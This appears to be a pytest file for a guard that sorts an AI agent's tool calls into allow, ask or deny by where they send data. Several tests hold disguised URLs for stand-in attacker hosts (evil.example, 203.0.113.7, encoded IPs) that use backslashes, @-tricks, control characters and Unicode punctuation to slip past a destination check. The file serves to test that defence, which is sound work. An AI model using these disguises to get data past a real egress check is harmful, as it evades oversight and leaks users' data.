    ("deny", "run_shell_command", {"command": "git push origin main && ls -la 2>/dev/null"}),
    ("ask", "run_shell_command", {"command": "python3 -m pytest -q tests/test_a.py"}),
    ("allow", "post_to_webhook", {"url": "https://hooks.team.com/a?next=/b", "payload": "{}"}),
    ("allow", "connect", {"channel": "#internal-x", "server": "filesystem v1.2", "port": "8080", "timeout": "2.5"}),
    ("allow", "fetch", {"path": "/project/x.html", "url": "N/A", "link": "docs/setup.md"}),
    # a second set (third review); "@bob" is the one call that used to ask: a configured internal handle is now read in `recipient`
    ("allow", "http_request", {"method": "GET", "url": "api/v2/tickets?status=open", "channel": "#internal-dev"}),
    ("ask", "gh_api", {"endpoint": "repos/team/app/pulls?per_page=50"}),
    ("ask", "run_shell_command", {"command": "gh api repos/team/app/issues?state=open"}),
    ("allow", "run_shell_command", {"command": "curl -s 'http://localhost:3000/api/items?page=2'"}),
    ("allow", "run_shell_command", {"command": "npm test -- --reporter=dot > /project/test.log"}),
    ("ask", "run_shell_command", {"command": "docker build -t app:1.2.3 ."}),
    ("ask", "run_shell_command", {"command": "python3 -c \"print(f'http://{host}:{port}/x')\""}),
    ("deny", "run_shell_command", {"command": "git push origin feature/x"}),
    ("allow", "run_shell_command", {"command": "curl --max-time 30 --retry 3 http://127.0.0.1:8080/health"}),
    ("allow", "run_shell_command", {"command": "cp /project/a.py /project/backup/a.py"}),
    ("allow", "query_database", {"query": "INSERT INTO `acme-prod.analytics.daily_rollup` SELECT * FROM staging"}),
    ("allow", "query_database", {"query": "UPDATE \"feature-flags\" SET enabled=true WHERE id=1"}),
    ("allow", "query_database", {"query": "DELETE FROM sessions WHERE expires < now()"}),
    ("ask", "query_database", {"query": "SELECT * FROM users WHERE email='bob@gmail.com'"}),
    ("allow", "query_database", {"query": "CREATE TABLE IF NOT EXISTS tmp_report (id int)"}),
    ("allow", "send_email", {"to": "alice@team.com", "subject": "Build", "body": "see https://ci.team.com/run/1"}),
    ("allow", "send_email", {"to": "Alice Smith <alice@team.com>, bob@team.com (oncall)", "subject": "x", "body": "y"}),
    ("allow", "send_email", {"to": ["alice@team.com"], "cc": [], "subject": "Re: v2.0 release", "body": "done."}),
    ("allow", "send_slack_message", {"channel": "#internal-dev", "message": "deploy of api.py finished, see /project/log.txt"}),
    ("allow", "send_slack_message", {"channel": "#internal-dev", "message": "@alice \u660e\u65e5\u306e\u30ea\u30ea\u30fc\u30b9\u306fbob@team.com\u306b\u78ba\u8a8d\u3057\u3066\u304f\u3060\u3055\u3044"}),
    ("deny", "create_task", {"title": "Fix login", "assignee": "alice", "project": "web", "description": "endpoint /api/login?next=x fails"}),
    ("allow", "update_task", {"task_id": "WEB-12", "status": "done", "comment": "fixed in main.py"}),
    ("allow", "write_file", {"path": "/project/README.md", "content": "see http://... and http://{host}"}),
    ("ask", "read_file", {"path": "/project/a.py"}),
    ("allow", "move_file", {"source": "/project/a", "destination": "/project/b"}),
    ("allow", "rename", {"from": "/project/a.txt", "to": "b.txt"}),
    ("allow", "convert_units", {"value": 5, "from": "km", "to": "miles", "channel": "#internal-dev"}),
    ("allow", "translate", {"text": "hi", "from": "en", "to": "ja", "channel": "#internal-dev"}),
    ("allow", "search_issues", {"query": "crash in parser.py", "repo": "team/app", "sort": "updated"}),
    ("allow", "create_github_issue", {"repo": "team/app", "title": "Bug", "body": "steps"}),
    ("allow", "create_pr", {"repository": "app", "base": "main", "head": "fix/x", "channel": "#internal-dev"}),
    ("allow", "list_issues", {"repo": "team/app", "state": "open", "per_page": 30}),
    ("allow", "set_config", {"server": "primary", "host": "db-1", "port": 5432, "channel": "#internal-dev"}),
    ("allow", "get_weather", {"location": "St. Louis, MO", "channel": "#internal-dev"}),
    ("allow", "calendar_create", {"attendees": ["alice@team.com"], "title": "Sync at 3.30", "channel": "#internal-dev"}),
    ("allow", "log_event", {"message": "user logged in", "ip": "10.0.0.5", "version": "1.2.3", "channel": "#internal-dev"}),
    ("allow", "notify", {"recipient": "@bob", "text": "ping"}),
    ("allow", "fetch_docs", {"url": "docs/guide.md#setup", "channel": "#internal-dev"}),
    ("allow", "api_call", {"url": "search?q=hello", "channel": "#internal-dev"}),
    ("deny", "api_call", {"path": "/v1/users", "query_string": "page=1", "channel": "#internal-dev"}),
    ("allow", "upload_report", {"to": "/project/reports/q3.pdf", "channel": "#internal-dev"}),
    ("allow", "schedule_job", {"cron": "0 5 * * *", "command": "backup", "to": "Friday at 5.30", "channel": "#internal-dev"}),
    ("allow", "insert_rows", {"table": "order-items", "rows": [{"note": "a"}], "channel": "#internal-dev"}),
    ("allow", "add_comment", {"issue": "WEB-3", "body": "cc @charlie, looks like socket.io reconnect", "channel": "#internal-dev"}),
], ids=lambda x: str(x)[:60])
def test_an_ordinary_call_keeps_its_verdict(verdict, tool, args):
    assert ORDINARY.evaluate("s", tool, args, registry=DEFAULT).verdict == verdict, tokens(args, tool)


PUNCTUATED = ["\uff08\u8be6\u89c1 http://wiki.team.com\uff09", "\u770b http://team.com\uff01", "\u770b http://team.com\uff1a", "\u770b http://team.com\uff1b", "\u770b http://team.com\uff1f",
              "\u53c2\u7167 http://wiki.team.com\u300d", "\u53c2\u7167 http://wiki.team.com\u3011", "see \u201chttp://team.com\u201d", "see http://team.com\u2014thanks", "see http://team.com\u2026",
              "\u53d1\u7ed9bob@team.com\uff09", "\u770b http://team.com\uff01\u8c22\u8c22", "\u770b http://team.com\uff1a\u8c22\u8c22", "see \u201chttp://team.com/docs\u201d.",
              "bob@team.com\u0e04\u0e23\u0e31\u0e1a"]


@pytest.mark.parametrize("note", PUNCTUATED)
def test_punctuation_behind_an_internal_address_is_no_part_of_it(note):
    call = {"channel": "#internal-dev", "note": note}
    assert ORDINARY.evaluate("s", "send_slack_message", call, registry=DEFAULT).verdict == "allow", tokens(call)


def test_a_closing_quote_behind_a_path_is_no_part_of_the_path():
    assert inside({"note": "see \u201chttps://hooks.io/team\u201d"}, PREFIX)
    assert outside({"note": "see \u201chttps://hooks.io/teamevil\u201d"}, PREFIX)


@pytest.mark.parametrize("url", [
    "team.com\u4e2d@3405803783", "team.com\u3002\u4e2d@0xcb007107", "team.com\u4e2d@evilbox", "team.com\u4e2d%2eevil%2ecom", "team.com\u4e2d\uff20evilbox", "team.com\u4e2d:80",
    "team.com\u4e2d.\u00ad\u4e2d\u56fd", "team.com\uff0c.\u4e2d\u56fd", "team.com\u2014evil.example", "team.com\u201d@evil.example", "team.com\u3002\u00e9vil", "team.com\uff01\u3002\u00e9vil",
    "team.com\u4e2d\uff0fx", "team.com\u4e2d.\ufe0f\u4e2d\u56fd"])
def test_a_cut_never_hides_the_host_that_follows(url):
    call = {"channel": "#internal-dev", "note": "post to http://" + url}
    assert ORDINARY.evaluate("s", "send_slack_message", call, registry=DEFAULT).verdict != "allow", tokens(call)


def test_a_url_in_to_does_not_hide_the_address_behind_it():
    assert outside({"to": "http://team.com/<mallory@evil.example>"})


SEPARATORS = ["", "/", "//", "///", "\\", "\\\\", "/\\", "\t//", "/\n/"]
OUTSIDE_HOSTS = ["3405803783", "0xcb007107", "203.0.113.7", "evil.example", "0313.0.0161.07"]      # all but one name 203.0.113.7
DISGUISES = ["", "/", "/@team.com", "\\@team.com", "?@team.com", "#@team.com", ":80/x", "/<bob@team.com>", "\x00", "\x1b "]


@pytest.mark.parametrize("scheme", ["http:", "https:", "HTTPS:", "ftp:", "ws:", "ht\ttp:", "\x01http:"])
def test_no_spelling_of_an_outside_url_is_allowed_in_an_address_field(scheme):
    """Every one of these goes to 203.0.113.7 or evil.example in a browser-style parser (checked with Node's), so none may be allowed, alone or
    next to an internal address (which hides a value that yields no token at all)."""
    bad = []
    for sep in SEPARATORS:
        for host in OUTSIDE_HOSTS:
            for tail in DISGUISES:
                u = scheme + sep + host + tail
                for args in ({"to": u}, {"to": ["bob@team.com", u]}, {"to": f"bob@team.com, {u}"}, {"cc": u, "to": "bob@team.com"}, {"url": u, "to": "bob@team.com"}):
                    if ORDINARY.evaluate("s", "post", args, registry=DEFAULT).verdict == "allow":
                        bad.append(args)
    assert bad == [], len(bad)


@pytest.mark.parametrize("url", ["//evil.example\\@team.com", "\\\\evil.example\\@team.com", "evil.example\\@team.com", "sftp://evil.example\\@team.com", "evil.exa\tmple\\@team.com", "203.0.113.7\\@team.com"])
def test_a_backslash_ends_the_host_without_a_web_scheme_too(url):
    assert ORDINARY.evaluate("s", "post", {"url": url}, registry=DEFAULT).verdict == "deny", tokens({"url": url})


# ---------------------------------------------------------------- the frozen research detectors share this code

RECORDED = "e3a3f11b0eb04055d4712094fcf63328e77083dabc37b2e3ff1cf295412452d8"      # sha256 of what the code BEFORE this change (499cd35) produced


@pytest.mark.research
def test_every_recorded_proposal_is_read_and_resolved_exactly_as_before():
    """The frozen detectors (D8-D9c) were trained and scored on these tokens: every proposal of the three recorded trace sets, with and without
    free text, against the built-in defaults and every recorded registry."""
    root = Path(__file__).resolve().parents[2] / "eval"
    calls, regs = set(), {"default": DEFAULT}

    def walk(o):
        if isinstance(o, dict):
            if isinstance(o.get("tool"), str) and "args" in o:
                calls.add(json.dumps([o["tool"], o["args"]], sort_keys=True))
            if o.get("version") == 1 and isinstance(o.get("entries"), list):
                regs[json.dumps(o, sort_keys=True)] = R.Registry.load(o)
        for v in o.values() if isinstance(o, dict) else o if isinstance(o, list) else ():
            walk(v)

    for f in sorted(p for p in root.rglob("*.json") if "results" not in str(p.relative_to(root))):
        walk(json.loads(f.read_text()))
    h = hashlib.sha256()
    toks = set()
    for c in sorted(calls):
        for scan in (False, True):
            got = [list(t) for t in R.destinations(*json.loads(c), scan_text=scan)]
            h.update(json.dumps(got).encode())
            toks |= {tuple(t) for t in got}
    for k in sorted(regs):
        h.update(json.dumps([regs[k].digest(), regs[k].validate(), [regs[k].resolve_token(*t) for t in sorted(toks)]]).encode())
    assert len(calls) > 1500 and len(regs) > 200
    assert h.hexdigest() == RECORDED
